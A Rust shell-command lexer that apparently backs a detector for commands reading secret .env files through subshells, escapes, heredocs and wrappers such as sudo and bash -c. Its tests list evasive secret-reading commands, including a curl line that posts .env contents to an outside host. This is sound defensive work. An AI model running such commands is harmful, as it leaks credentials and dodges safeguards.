//! Shell command lexer: segment splitting (including double-quoted substitutions),
//! heredoc extraction, ANSI-C `$'...'` decoding, wrapper unwrapping, and variable substitution.

use std::collections::HashMap;

const MAX_LEX_DEPTH: u8 = 6;

fn find_matching_paren(chars: &[char], start_after_open: usize) -> Option<usize> {
    let mut i = start_after_open;
    let mut depth: usize = 1;
    let mut in_single = false;
    let mut in_double = false;
    let mut escaped = false;

    while i < chars.len() {
        let c = chars[i];
        if escaped {
            escaped = false;
            i += 1;
            continue;
        }
        if c == '\\' && !in_single {
            escaped = true;
            i += 1;
            continue;
        }
        if c == '\'' && !in_double {
            in_single = !in_single;
            i += 1;
            continue;
        }
        if c == '"' && !in_single {
            in_double = !in_double;
            i += 1;
            continue;
        }
        if !in_single && !in_double {
            if c == '(' {
                depth += 1;
            } else if c == ')' {
                depth -= 1;
                if depth == 0 {
                    return Some(i);
                }
            }
        }
        i += 1;
    }
    None
}

fn find_matching_backtick(chars: &[char], start_after_open: usize) -> Option<usize> {
    let mut i = start_after_open;
    let mut escaped = false;
    while i < chars.len() {
        let c = chars[i];
        if escaped {
            escaped = false;
            i += 1;
            continue;
        }
        if c == '\\' {
            escaped = true;
            i += 1;
            continue;
        }
        if c == '`' {
            return Some(i);
        }
        i += 1;
    }
    None
}

pub fn split_shell_segments(cmd: &str) -> Vec<String> {
    let mut out = Vec::new();
    split_shell_segments_depth(cmd, 0, &mut out);
    out
}

fn split_shell_segments_depth(cmd: &str, depth: u8, out: &mut Vec<String>) {
    if depth > MAX_LEX_DEPTH {
        return;
    }
    let chars: Vec<char> = cmd.chars().collect();
    let mut cur = String::new();
    let mut i = 0;
    let mut in_single = false;
    let mut in_double = false;
    let mut escaped = false;

    while i < chars.len() {
        let c = chars[i];
        if escaped {
            cur.push(c);
            escaped = false;
            i += 1;
            continue;
        }
        if c == '\\' && !in_single {
            cur.push(c);
            escaped = true;
            i += 1;
            continue;
        }
        // ANSI-C $'...' behaves like single-quoted for segment splitting.
        if !in_single && !in_double && c == '$' && chars.get(i + 1) == Some(&'\'') {
            cur.push('$');
            cur.push('\'');
            i += 2;
            let mut ansi_esc = false;
            while i < chars.len() {
                let ac = chars[i];
                cur.push(ac);
                if ansi_esc {
                    ansi_esc = false;
                } else if ac == '\\' {
                    ansi_esc = true;
                } else if ac == '\'' {
                    i += 1;
                    break;
                }
                i += 1;
            }
            continue;
        }
        if c == '\'' && !in_double {
            in_single = !in_single;
            cur.push(c);
            i += 1;
            continue;
        }
        if c == '"' && !in_single {
            in_double = !in_double;
            cur.push(c);
            i += 1;
            continue;
        }

        // Parse $(...) and `...` both unquoted AND inside double quotes, keeping outer command intact.
        if !in_single {
            if c == '$' && chars.get(i + 1) == Some(&'(') {
                if let Some(end) = find_matching_paren(&chars, i + 2) {
                    let inner: String = chars[i + 2..end].iter().collect();
                    for ch in &chars[i..=end] {
                        cur.push(*ch);
                    }
                    split_shell_segments_depth(&inner, depth + 1, out);
                    i = end + 1;
                    continue;
                } else {
                    if !cur.trim().is_empty() {
                        out.push(cur.trim().to_string());
                    }
                    cur.clear();
                    i += 2;
                    continue;
                }
            }
            if c == '`' {
                if let Some(end) = find_matching_backtick(&chars, i + 1) {
                    let inner: String = chars[i + 1..end].iter().collect();
                    let unescaped = inner
                        .replace("\\`", "`")
                        .replace("\\$", "$")
                        .replace("\\\\", "\\");
                    for ch in &chars[i..=end] {
                        cur.push(*ch);
                    }
                    split_shell_segments_depth(&unescaped, depth + 1, out);
                    i = end + 1;
                    continue;
                } else {
                    if !cur.trim().is_empty() {
                        out.push(cur.trim().to_string());
                    }
                    cur.clear();
                    i += 1;
                    continue;
                }
            }
        }

        if !in_single && !in_double {
            if (c == '<' || c == '>')
                && chars.get(i + 1) == Some(&'(')
                && let Some(end) = find_matching_paren(&chars, i + 2)
            {
                let inner: String = chars[i + 2..end].iter().collect();
                split_shell_segments_depth(&inner, depth + 1, out);
                i = end + 1;
                continue;
            }
            if c == ';' || c == '\n' || c == '|' || c == '&' {
                if c == '&'
                    && (chars.get(i + 1) == Some(&'>')
                        || (i > 0 && matches!(chars[i - 1], '>' | '<')))
                {
                    cur.push(c);
                    i += 1;
                    continue;
                }
                if !cur.trim().is_empty() {
                    out.push(cur.trim().to_string());
                }
                cur.clear();
                if (c == '&' && chars.get(i + 1) == Some(&'&'))
                    || (c == '|' && chars.get(i + 1) == Some(&'|'))
                {
                    i += 2;
                } else {
                    i += 1;
                }
                continue;
            }
        }
        cur.push(c);
        i += 1;
    }
    if !cur.trim().is_empty() {
        out.push(cur.trim().to_string());
    }
}

fn decode_ansi_c_escapes(chars: &[char], start: usize) -> (String, usize) {
    let mut out = String::new();
    let mut i = start;
    while i < chars.len() {
        let c = chars[i];
        if c == '\'' {
            return (out, i + 1);
        }
        if c != '\\' {
            out.push(c);
            i += 1;
            continue;
        }
        i += 1;
        let Some(&esc) = chars.get(i) else {
            break;
        };
        match esc {
            'a' => {
                out.push('\x07');
                i += 1;
            }
            'b' => {
                out.push('\x08');
                i += 1;
            }
            'e' | 'E' => {
                out.push('\x1b');
                i += 1;
            }
            'f' => {
                out.push('\x0c');
                i += 1;
            }
            'n' => {
                out.push('\n');
                i += 1;
            }
            'r' => {
                out.push('\r');
                i += 1;
            }
            't' => {
                out.push('\t');
                i += 1;
            }
            'v' => {
                out.push('\x0b');
                i += 1;
            }
            '\\' | '\'' | '"' => {
                out.push(esc);
                i += 1;
            }
            'x' => {
                i += 1;
                let mut hex = String::new();
                for _ in 0..2 {
                    if let Some(&hc) = chars.get(i)
                        && hc.is_ascii_hexdigit()
                    {
                        hex.push(hc);
                        i += 1;
                    } else {
                        break;
                    }
                }
                if let Ok(val) = u8::from_str_radix(&hex, 16) {
                    out.push(val as char);
                }
            }
            'u' | 'U' => {
                let max_digits = if esc == 'u' { 4 } else { 8 };
                i += 1;
                let mut hex = String::new();
                for _ in 0..max_digits {
                    if let Some(&hc) = chars.get(i)
                        && hc.is_ascii_hexdigit()
                    {
                        hex.push(hc);
                        i += 1;
                    } else {
                        break;
                    }
                }
                if let Ok(code) = u32::from_str_radix(&hex, 16)
                    && let Some(ch) = char::from_u32(code)
                {
                    out.push(ch);
                }
            }
            '0'..='7' => {
                let mut oct = String::new();
                for _ in 0..3 {
                    if let Some(&oc) = chars.get(i)
                        && ('0'..='7').contains(&oc)
                    {
                        oct.push(oc);
                        i += 1;
                    } else {
                        break;
                    }
                }
                if let Ok(val) = u8::from_str_radix(&oct, 8) {
                    out.push(val as char);
                }
            }
            other => {
                out.push(other);
                i += 1;
            }
        }
    }
    (out, i)
}

fn is_windows_path_prefix(cur: &str) -> bool {
    if cur == "." || cur == ".." {
        return true;
    }
    let bytes = cur.as_bytes();
    bytes.len() == 2 && bytes[0].is_ascii_alphabetic() && bytes[1] == b':'
}

fn tokenize_shell_words_impl(segment: &str, preserve_all_backslashes: bool) -> Vec<String> {
    let mut tokens = Vec::new();
    let mut cur = String::new();
    let mut in_single = false;
    let mut in_double = false;
    let mut escaped = false;
    let mut had_token = false;
    let mut in_win_path = false;
    let chars: Vec<char> = segment.chars().collect();
    let mut i = 0;

    while i < chars.len() {
        let c = chars[i];
        if escaped {
            cur.push(c);
            escaped = false;
            had_token = true;
            i += 1;
            continue;
        }
        if c == '\\' && !in_single {
            if preserve_all_backslashes {
                if (in_double && matches!(chars.get(i + 1), Some('"' | '\\')))
                    || (!in_double && chars.get(i + 1).is_some_and(|ch| ch.is_whitespace()))
                {
                    escaped = true;
                    had_token = true;
                    i += 1;
                    continue;
                }
                cur.push(c);
                had_token = true;
                i += 1;
                continue;
            }
            if (in_win_path || is_windows_path_prefix(&cur))
                && !(in_double && chars.get(i + 1) == Some(&'"'))
            {
                in_win_path = true;
                cur.push(c);
                had_token = true;
                i += 1;
                continue;
            }
            escaped = true;
            had_token = true;
            i += 1;
            continue;
        }
        if !in_single && !in_double && c == '$' && chars.get(i + 1) == Some(&'\'') {
            let (decoded, next_i) = decode_ansi_c_escapes(&chars, i + 2);
            cur.push_str(&decoded);
            had_token = true;
            i = next_i;
            continue;
        }
        if c == '\'' && !in_double {
            in_single = !in_single;
            had_token = true;
            i += 1;
            continue;
        }
        if c == '"' && !in_single {
            in_double = !in_double;
            had_token = true;
            i += 1;
            continue;
        }
        if !in_single && !in_double {
            if c == '$'
                && chars.get(i + 1) == Some(&'(')
                && let Some(end) = find_matching_paren(&chars, i + 2)
            {
                cur.extend(&chars[i..=end]);
                had_token = true;
                i = end + 1;
                continue;
            }
            if c == '`'
                && let Some(end) = find_matching_backtick(&chars, i + 1)
            {
                cur.extend(&chars[i..=end]);
                had_token = true;
                i = end + 1;
                continue;
            }
            if c.is_whitespace() {
                if had_token || !cur.is_empty() {
                    tokens.push(std::mem::take(&mut cur));
                    had_token = false;
                }
                in_win_path = false;
                i += 1;
                continue;
            }
            if c == '<' || c == '>' {
                // Flush preceding token unless it is just an fd prefix like `2` or `&`.
                if (had_token || !cur.is_empty()) && !matches!(cur.as_str(), "0" | "1" | "2" | "&")
                {
                    tokens.push(std::mem::take(&mut cur));
                } else {
                    cur.clear();
                }
                had_token = false;
                in_win_path = false;
                if c == '<' {
                    if chars.get(i + 1) == Some(&'<') {
                        if chars.get(i + 2) == Some(&'<') {
                            tokens.push("<<<".to_string());
                            i += 3;
                        } else if chars.get(i + 2) == Some(&'-') {
                            tokens.push("<<-".to_string());
                            i += 3;
                        } else {
                            tokens.push("<<".to_string());
                            i += 2;
                        }
                    } else if chars.get(i + 1) == Some(&'>') {
                        tokens.push("<>".to_string());
                        i += 2;
                    } else {
                        tokens.push("<".to_string());
                        i += 1;
                    }
                } else if chars.get(i + 1) == Some(&'>') {
                    tokens.push(">>".to_string());
                    i += 2;
                } else if chars.get(i + 1) == Some(&'|') {
                    tokens.push(">".to_string());
                    i += 2;
                } else {
                    tokens.push(">".to_string());
                    i += 1;
                    if chars.get(i) == Some(&'&')
                        && let Some(&after) = chars.get(i + 1)
                        && !after.is_whitespace()
                        && after != '-'
                        && !after.is_ascii_digit()
                    {
                        i += 1;
                    }
                }
                continue;
            }
        }
        cur.push(c);
        had_token = true;
        i += 1;
    }
    if had_token || !cur.is_empty() {
        tokens.push(cur);
    }
    tokens
}

pub fn tokenize_shell_words(segment: &str) -> Vec<String> {
    tokenize_shell_words_impl(segment, false)
}

pub fn tokenize_shell_words_preserving_backslash(segment: &str) -> Vec<String> {
    tokenize_shell_words_impl(segment, true)
}

pub fn is_env_assignment(tok: &str) -> bool {
    if let Some((lhs, _)) = tok.split_once('=') {
        !lhs.is_empty()
            && !lhs.starts_with('-')
            && lhs.bytes().all(|b| b.is_ascii_alphanumeric() || b == b'_')
    } else {
        false
    }
}

/// Extract `(header_line, body)` pairs for any shell heredocs in `command`.
pub fn extract_heredocs(command: &str) -> Vec<(String, String)> {
    let lines: Vec<&str> = command.lines().collect();
    let mut results = Vec::new();
    let mut i = 0;

    while i < lines.len() {
        let line = lines[i];
        if let Some((delim, strip_tabs)) = find_heredoc_delimiter(line) {
            let mut body_lines = Vec::new();
            let mut j = i + 1;
            while j < lines.len() {
                let candidate = if strip_tabs {
                    lines[j].trim_start_matches('\t')
                } else {
                    lines[j]
                };
                if candidate == delim {
                    break;
                }
                body_lines.push(lines[j]);
                j += 1;
            }
            results.push((line.to_string(), body_lines.join("\n")));
            i = j + 1;
        } else {
            i += 1;
        }
    }
    results
}

fn find_heredoc_delimiter(line: &str) -> Option<(String, bool)> {
    let bytes = line.as_bytes();
    let mut idx = 0;
    let mut in_single = false;
    let mut in_double = false;
    while idx + 1 < bytes.len() {
        let b = bytes[idx];
        if b == b'\'' && !in_double {
            in_single = !in_single;
            idx += 1;
            continue;
        }
        if b == b'"' && !in_single {
            in_double = !in_double;
            idx += 1;
            continue;
        }
        if !in_single && !in_double && b == b'<' && bytes[idx + 1] == b'<' {
            if bytes.get(idx + 2) == Some(&b'<') {
                idx += 3;
                continue;
            }
            let mut pos = idx + 2;
            let mut strip_tabs = false;
            if bytes.get(pos) == Some(&b'-') {
                strip_tabs = true;
                pos += 1;
            }
            while pos < bytes.len() && bytes[pos].is_ascii_whitespace() {
                pos += 1;
            }
            if pos >= bytes.len() {
                return None;
            }
            let rest = &line[pos..];
            let delim = if let Some(stripped) = rest.strip_prefix('\'') {
                stripped.split('\'').next().unwrap_or("").to_string()
            } else if let Some(stripped) = rest.strip_prefix('"') {
                stripped.split('"').next().unwrap_or("").to_string()
            } else {
                rest.split(|c: char| c.is_whitespace() || matches!(c, ';' | '|' | '&' | '>' | '<'))
                    .next()
                    .unwrap_or("")
                    .replace('\\', "")
            };
            if !delim.is_empty() {
                return Some((delim, strip_tabs));
            }
        }
        idx += 1;
    }
    None
}

pub struct UnwrappedCommand {
    pub env_assignments: Vec<(String, String)>,
    pub verb_idx: usize,
    pub extra_scripts: Vec<String>,
}

/// Skip shell control keywords, `KEY=VAL` env assignments, and command wrappers past their flags.
pub fn unwrap_command_prefix(tokens: &[String]) -> UnwrappedCommand {
    let mut idx = 0;
    let mut env_assignments = Vec::new();
    let mut extra_scripts = Vec::new();

    loop {
        while idx < tokens.len() {
            let tok = tokens[idx].as_str();
            if is_env_assignment(tok) {
                if let Some((k, v)) = tok.split_once('=') {
                    env_assignments.push((k.to_string(), v.to_string()));
                }
                idx += 1;
                continue;
            }
            if matches!(
                tok,
                "if" | "then" | "elif" | "else" | "do" | "while" | "until" | "!" | "{" | "("
            ) {
                idx += 1;
                continue;
            }
            break;
        }
        if idx >= tokens.len() {
            break;
        }
        let raw_verb = tokens[idx].as_str().trim_start_matches(['(', '{']);
        let base_raw = raw_verb.rsplit(['/', '\\']).next().unwrap_or(raw_verb);
        let base_lc = base_raw.to_ascii_lowercase();
        let base = base_lc.strip_suffix(".exe").unwrap_or(&base_lc);
        match base {
            "env" => {
                idx += 1;
                while idx < tokens.len() {
                    let arg = tokens[idx].as_str();
                    if arg == "--" {
                        idx += 1;
                        break;
                    }
                    if matches!(arg, "-u" | "--unset" | "-C" | "--chdir") {
                        idx += 2;
                        continue;
                    }
                    if matches!(arg, "-S" | "--split-string") {
                        if let Some(s) = tokens.get(idx + 1) {
                            extra_scripts.push(s.clone());
                        }
                        idx += 2;
                        continue;
                    }
                    if let Some(s) = arg.strip_prefix("--split-string=") {
                        extra_scripts.push(s.to_string());
                        idx += 1;
                        continue;
                    }
                    if arg.starts_with('-')
                        && !arg.starts_with("--")
                        && let Some(s_pos) = arg[1..].find('S')
                    {
                        let after = &arg[1 + s_pos + 1..];
                        if after.is_empty() {
                            if let Some(s) = tokens.get(idx + 1) {
                                extra_scripts.push(s.clone());
                            }
                            idx += 2;
                        } else {
                            extra_scripts.push(after.to_string());
                            idx += 1;
                        }
                        continue;
                    }
                    if arg.starts_with('-') {
                        idx += 1;
                        continue;
                    }
                    if is_env_assignment(arg) {
                        if let Some((k, v)) = arg.split_once('=') {
                            env_assignments.push((k.to_string(), v.to_string()));
                        }
                        idx += 1;
                        continue;
                    }
                    break;
                }
            }
            "sudo" => {
                idx += 1;
                while idx < tokens.len() {
                    let arg = tokens[idx].as_str();
                    if arg == "--" {
                        idx += 1;
                        break;
                    }
                    if matches!(
                        arg,
                        "-u" | "-g"
                            | "-C"
                            | "-D"
                            | "-h"
                            | "-p"
                            | "-r"
                            | "-t"
                            | "-T"
                            | "-U"
                            | "--user"
                            | "--group"
                            | "--host"
                            | "--prompt"
                            | "--role"
                            | "--type"
                            | "--chdir"
                            | "--close-from"
                            | "--other-user"
                            | "--command-timeout"
                    ) {
                        idx += 2;
                        continue;
                    }
                    if arg.starts_with('-') {
                        idx += 1;
                        continue;
                    }
                    break;
                }
            }
            "doas" => {
                idx += 1;
                while idx < tokens.len() {
                    let arg = tokens[idx].as_str();
                    if arg == "--" {
                        idx += 1;
                        break;
                    }
                    if matches!(arg, "-u" | "-C") {
                        idx += 2;
                        continue;
                    }
                    if arg.starts_with('-') {
                        idx += 1;
                        continue;
                    }
                    break;
                }
            }
            "pkexec" => {
                idx += 1;
                while idx < tokens.len() {
                    let arg = tokens[idx].as_str();
                    if arg == "--" {
                        idx += 1;
                        break;
                    }
                    if arg == "--user" {
                        idx += 2;
                        continue;
                    }
                    if arg.starts_with('-') {
                        idx += 1;
                        continue;
                    }
                    break;
                }
            }
            "timeout" => {
                idx += 1;
                while idx < tokens.len() {
                    let arg = tokens[idx].as_str();
                    if arg == "--" {
                        idx += 1;
                        break;
                    }
                    if matches!(arg, "-k" | "-s" | "--kill-after" | "--signal") {
                        idx += 2;
                        continue;
                    }
                    if arg.starts_with('-') {
                        idx += 1;
                        continue;
                    }
                    // Consume the duration positional argument.
                    idx += 1;
                    break;
                }
            }
            "nice" => {
                idx += 1;
                while idx < tokens.len() {
                    let arg = tokens[idx].as_str();
                    if arg == "--" {
                        idx += 1;
                        break;
                    }
                    if matches!(arg, "-n" | "--adjustment") {
                        idx += 2;
                        continue;
                    }
                    if arg.starts_with('-') {
                        idx += 1;
                        continue;
                    }
                    break;
                }
            }
            "stdbuf" => {
                idx += 1;
                while idx < tokens.len() {
                    let arg = tokens[idx].as_str();
                    if arg == "--" {
                        idx += 1;
                        break;
                    }
                    if matches!(arg, "-i" | "-o" | "-e") {
                        idx += 2;
                        continue;
                    }
                    if arg.starts_with('-') {
                        idx += 1;
                        continue;
                    }
                    break;
                }
            }
            "exec" => {
                idx += 1;
                while idx < tokens.len() {
                    let arg = tokens[idx].as_str();
                    if arg == "--" {
                        idx += 1;
                        break;
                    }
                    if arg == "-a" {
                        idx += 2;
                        continue;
                    }
                    if arg.starts_with('-') {
                        idx += 1;
                        continue;
                    }
                    break;
                }
            }
            "chrt" => {
                idx += 1;
                while idx < tokens.len() {
                    let arg = tokens[idx].as_str();
                    if arg == "--" {
                        idx += 1;
                        break;
                    }
                    if matches!(
                        arg,
                        "-T" | "--sched-runtime"
                            | "-D"
                            | "--sched-deadline"
                            | "-P"
                            | "--sched-period"
                    ) {
                        idx += 2;
                        continue;
                    }
                    if arg.starts_with('-') {
                        idx += 1;
                        continue;
                    }
                    if arg.parse::<u32>().is_ok() && tokens.get(idx + 1).is_some() {
                        idx += 1;
                    }
                    break;
                }
            }
            "ionice" => {
                idx += 1;
                while idx < tokens.len() {
                    let arg = tokens[idx].as_str();
                    if arg == "--" {
                        idx += 1;
                        break;
                    }
                    if matches!(
                        arg,
                        "-c" | "--class"
                            | "-n"
                            | "--classdata"
                            | "-p"
                            | "--pid"
                            | "-P"
                            | "--pgid"
                            | "-u"
                            | "--uid"
                    ) {
                        idx += 2;
                        continue;
                    }
                    if arg.starts_with('-') {
                        idx += 1;
                        continue;
                    }
                    break;
                }
            }
            "taskset" => {
                idx += 1;
                while idx < tokens.len() {
                    let arg = tokens[idx].as_str();
                    if arg == "--" {
                        idx += 1;
                        break;
                    }
                    if matches!(arg, "-c" | "--cpu-list") {
                        idx += 2;
                        continue;
                    }
                    if arg.starts_with('-') {
                        idx += 1;
                        continue;
                    }
                    if !arg.is_empty()
                        && !arg.contains('/')
                        && arg.bytes().all(|b| {
                            b.is_ascii_hexdigit() || matches!(b, b'x' | b'X' | b',' | b'-')
                        })
                        && tokens.get(idx + 1).is_some()
                    {
                        idx += 1;
                    }
                    break;
                }
            }
            "su" => {
                let mut cur_i = idx + 1;
                while cur_i < tokens.len() {
                    let arg = tokens[cur_i].as_str();
                    if arg == "--" {
                        break;
                    }
                    if matches!(arg, "-c" | "--command") {
                        if let Some(s) = tokens.get(cur_i + 1) {
                            extra_scripts.push(s.clone());
                        }
                        cur_i += 2;
                        continue;
                    }
                    if let Some(s) = arg.strip_prefix("--command=") {
                        extra_scripts.push(s.to_string());
                        cur_i += 1;
                        continue;
                    }
                    if matches!(
                        arg,
                        "-s" | "--shell" | "-g" | "--group" | "-G" | "--supp-group"
                    ) {
                        cur_i += 2;
                        continue;
                    }
                    if arg.starts_with('-') {
                        cur_i += 1;
                        continue;
                    }
                    if tokens.get(cur_i + 1).is_some_and(|next| {
                        matches!(next.as_str(), "-c" | "--command")
                            || next.starts_with("--command=")
                    }) {
                        cur_i += 1;
                        continue;
                    }
                    break;
                }
                break;
            }
            "script" => {
                let mut cur_i = idx + 1;
                while cur_i < tokens.len() {
                    let arg = tokens[cur_i].as_str();
                    if matches!(arg, "-c" | "--command") {
                        if let Some(s) = tokens.get(cur_i + 1) {
                            extra_scripts.push(s.clone());
                        }
                        cur_i += 2;
                        continue;
                    }
                    if let Some(s) = arg.strip_prefix("--command=") {
                        extra_scripts.push(s.to_string());
                        cur_i += 1;
                        continue;
                    }
                    cur_i += 1;
                }
                break;
            }
            "cmd" => {
                if let Some(c_pos) = tokens[idx + 1..]
                    .iter()
                    .position(|a| matches!(a.to_ascii_lowercase().as_str(), "/c" | "/k"))
                {
                    let start = idx + 1 + c_pos + 1;
                    if start < tokens.len() {
                        extra_scripts.push(tokens[start..].join(" "));
                    }
                }
                break;
            }
            "command" | "builtin" | "nohup" | "time" | "setsid" => {
                idx += 1;
                while idx < tokens.len() {
                    let arg = tokens[idx].as_str();
                    if arg == "--" {
                        idx += 1;
                        break;
                    }
                    if arg.starts_with('-') {
                        idx += 1;
                        continue;
                    }
                    break;
                }
            }
            _ => break,
        }
    }

    UnwrappedCommand {
        env_assignments,
        verb_idx: idx,
        extra_scripts,
    }
}

/// Extract script argument after `bash`/`sh` `-c` (skipping flags and `--` even after `-c`).
pub fn extract_shell_c_script(args: &[String]) -> Option<&str> {
    let mut i = 0;
    let mut saw_c = false;

    while i < args.len() {
        let arg = args[i].as_str();
        if arg == "--" {
            if saw_c {
                return args.get(i + 1).map(String::as_str);
            }
            return None;
        }
        if !saw_c {
            if matches!(arg, "-o" | "+o" | "-O" | "+O") {
                i += 2;
                continue;
            }
            if arg.starts_with('-') && !arg.starts_with("--") {
                if arg[1..].contains('c') {
                    saw_c = true;
                }
                i += 1;
                continue;
            }
            if arg.starts_with("--") || arg.starts_with('+') {
                i += 1;
                continue;
            }
            return None;
        }
        // After `-c`: still skip shell flags (e.g. `bash -c -e 'cat .env'`) before script.
        if matches!(arg, "-o" | "+o" | "-O" | "+O") {
            i += 2;
            continue;
        }
        if arg.starts_with('-') || arg.starts_with('+') {
            i += 1;
            continue;
        }
        return Some(arg);
    }
    None
}

fn find_matching_brace(chars: &[char], start_after_open: usize) -> Option<usize> {
    let mut i = start_after_open;
    let mut depth: usize = 1;
    while i < chars.len() {
        match chars[i] {
            '\\' => {
                i += 2;
                continue;
            }
            '{' => depth += 1,
            '}' => {
                depth -= 1;
                if depth == 0 {
                    return Some(i);
                }
            }
            _ => {}
        }
        i += 1;
    }
    None
}

fn expand_braced_param(inner: &str, vars: &HashMap<String, String>, depth: u8) -> Option<String> {
    let name_end = inner
        .find(|c: char| !(c.is_ascii_alphanumeric() || c == '_'))
        .unwrap_or(inner.len());
    if name_end == 0 {
        return None;
    }
    let name = &inner[..name_end];
    let rest = &inner[name_end..];
    if rest.is_empty() {
        return vars.get(name).cloned();
    }
    if let Some(def) = rest.strip_prefix(":-") {
        return Some(match vars.get(name) {
            Some(v) if !v.is_empty() => v.clone(),
            _ => expand_shell_vars_depth(def, vars, depth + 1),
        });
    }
    if let Some(def) = rest.strip_prefix('-') {
        return Some(match vars.get(name) {
            Some(v) => v.clone(),
            None => expand_shell_vars_depth(def, vars, depth + 1),
        });
    }
    if let Some(def) = rest.strip_prefix(":=") {
        return Some(match vars.get(name) {
            Some(v) if !v.is_empty() => v.clone(),
            _ => expand_shell_vars_depth(def, vars, depth + 1),
        });
    }
    if let Some(def) = rest.strip_prefix('=') {
        return Some(match vars.get(name) {
            Some(v) => v.clone(),
            None => expand_shell_vars_depth(def, vars, depth + 1),
        });
    }
    if let Some(alt) = rest.strip_prefix(":+") {
        return Some(match vars.get(name) {
            Some(v) if v.is_empty() => String::new(),
            _ => expand_shell_vars_depth(alt, vars, depth + 1),
        });
    }
    if let Some(alt) = rest.strip_prefix('+') {
        return Some(expand_shell_vars_depth(alt, vars, depth + 1));
    }
    if let Some(pat) = rest.strip_prefix("##").or_else(|| rest.strip_prefix('#'))
        && let Some(val) = vars.get(name)
    {
        let pat_exp = expand_shell_vars_depth(pat, vars, depth + 1);
        return Some(val.strip_prefix(&pat_exp).unwrap_or(val).to_string());
    }
    if let Some(pat) = rest.strip_prefix("%%").or_else(|| rest.strip_prefix('%'))
        && let Some(val) = vars.get(name)
    {
        let pat_exp = expand_shell_vars_depth(pat, vars, depth + 1);
        return Some(val.strip_suffix(&pat_exp).unwrap_or(val).to_string());
    }
    if let Some(body) = rest.strip_prefix("//")
        && let Some(val) = vars.get(name)
    {
        let (pat, rep) = body.split_once('/').unwrap_or((body, ""));
        let pat_exp = expand_shell_vars_depth(pat, vars, depth + 1);
        let rep_exp = expand_shell_vars_depth(rep, vars, depth + 1);
        return Some(val.replace(&pat_exp, &rep_exp));
    }
    if let Some(body) = rest.strip_prefix('/')
        && let Some(val) = vars.get(name)
    {
        let (pat, rep) = body.split_once('/').unwrap_or((body, ""));
        let pat_exp = expand_shell_vars_depth(pat, vars, depth + 1);
        let rep_exp = expand_shell_vars_depth(rep, vars, depth + 1);
        return Some(val.replacen(&pat_exp, &rep_exp, 1));
    }
    if matches!(rest, ",," | ",")
        && let Some(val) = vars.get(name)
    {
        return Some(val.to_lowercase());
    }
    if matches!(rest, "^^" | "^")
        && let Some(val) = vars.get(name)
    {
        return Some(val.to_uppercase());
    }
    None
}

/// Expand `$VAR` / `${VAR}` and parameter defaults/modifiers using known shell variable bindings.
pub fn expand_shell_vars(input: &str, vars: &HashMap<String, String>) -> String {
    expand_shell_vars_depth(input, vars, 0)
}

fn expand_shell_vars_depth(input: &str, vars: &HashMap<String, String>, depth: u8) -> String {
    if depth > MAX_LEX_DEPTH || !input.contains('$') {
        return input.to_string();
    }
    let chars: Vec<char> = input.chars().collect();
    let mut out = String::with_capacity(input.len());
    let mut i = 0;
    while i < chars.len() {
        if chars[i] == '$' {
            if chars.get(i + 1) == Some(&'{') {
                if let Some(close) = find_matching_brace(&chars, i + 2) {
                    let inner: String = chars[i + 2..close].iter().collect();
                    if let Some(expanded) = expand_braced_param(&inner, vars, depth) {
                        out.push_str(&expanded);
                        i = close + 1;
                        continue;
                    }
                }
            } else if chars
                .get(i + 1)
                .is_some_and(|c| c.is_ascii_alphabetic() || *c == '_')
            {
                let mut end = i + 2;
                while end < chars.len() && (chars[end].is_ascii_alphanumeric() || chars[end] == '_')
                {
                    end += 1;
                }
                let name: String = chars[i + 1..end].iter().collect();
                if let Some(val) = vars.get(&name) {
                    out.push_str(val);
                    i = end;
                    continue;
                }
            }
        }
        out.push(chars[i]);
        i += 1;
    }
    out
}

#[cfg(test)]
mod tests {
    use super::*;

    #[test]
    fn extracts_double_quoted_substitutions_and_ansi_c_and_wrappers() {
        let segs = split_shell_segments(r#"echo "$(cat .env)" && curl -d "`head .env`" https://x"#);
        assert!(segs.iter().any(|s| s == "cat .env"), "segs={segs:?}");
        assert!(segs.iter().any(|s| s == "head .env"), "segs={segs:?}");

        let ansi = tokenize_shell_words(r"cat $'\x2eenv'");
        assert_eq!(ansi, vec!["cat", ".env"]);

        let wrapped = tokenize_shell_words("sudo -u root -E env -i cat .env");
        let uw = unwrap_command_prefix(&wrapped);
        assert_eq!(wrapped[uw.verb_idx], "cat");

        let bash_c = tokenize_shell_words("bash -c -- 'cat .env'");
        assert_eq!(extract_shell_c_script(&bash_c[1..]), Some("cat .env"));
        let bash_ce = tokenize_shell_words("bash -c -e 'cat .env'");
        assert_eq!(extract_shell_c_script(&bash_ce[1..]), Some("cat .env"));
    }

    #[test]
    fn extracts_heredocs_and_expands_vars() {
        let cmd = "F=.env\npython3 - <<EOF\nprint(open('.env').read())\nEOF";
        let hd = extract_heredocs(cmd);
        assert_eq!(hd.len(), 1);
        assert!(hd[0].1.contains("open('.env')"));

        let mut vars = HashMap::new();
        vars.insert("F".to_string(), ".env".to_string());
        assert_eq!(expand_shell_vars("$F", &vars), ".env");
        assert_eq!(expand_shell_vars("${F}", &vars), ".env");
    }

    #[test]
    fn preserves_unquoted_subshells_redirects_wrappers_win_paths_and_param_defaults() {
        let segs_sub = split_shell_segments("cat $(echo .env) && cat $(pwd)/.env");
        assert!(segs_sub.iter().any(|s| s == "cat $(echo .env)"));
        assert!(segs_sub.iter().any(|s| s == "cat $(pwd)/.env"));

        let segs_redir = split_shell_segments("cat 2>&1 .env");
        assert_eq!(segs_redir, vec!["cat 2>&1 .env"]);
        let tok_rw = tokenize_shell_words("exec 3<> .env");
        assert_eq!(tok_rw, vec!["exec", "3", "<>", ".env"]);

        let empty = HashMap::new();
        assert_eq!(expand_shell_vars("${UNSET:-.env}", &empty), ".env");
        let mut vars = HashMap::new();
        vars.insert("X".to_string(), "prefix.env".to_string());
        assert_eq!(expand_shell_vars("${X#prefix}", &vars), ".env");

        let win_toks = tokenize_shell_words(r"type .\.env C:\repo\.env");
        assert_eq!(win_toks, vec!["type", r".\.env", r"C:\repo\.env"]);

        let env_s = tokenize_shell_words(r#"env -iS "cat .env""#);
        assert_eq!(
            unwrap_command_prefix(&env_s).extra_scripts,
            vec!["cat .env"]
        );

        let bash_ext = tokenize_shell_words("bash -O extglob -c 'cat .env'");
        assert_eq!(extract_shell_c_script(&bash_ext[1..]), Some("cat .env"));

        let sudo_long = tokenize_shell_words("sudo --user root cat .env");
        let uw_sudo = unwrap_command_prefix(&sudo_long);
        assert_eq!(sudo_long[uw_sudo.verb_idx], "cat");

        let exec_a = tokenize_shell_words("exec -a fake cat .env");
        let uw_exec = unwrap_command_prefix(&exec_a);
        assert_eq!(exec_a[uw_exec.verb_idx], "cat");
    }
}
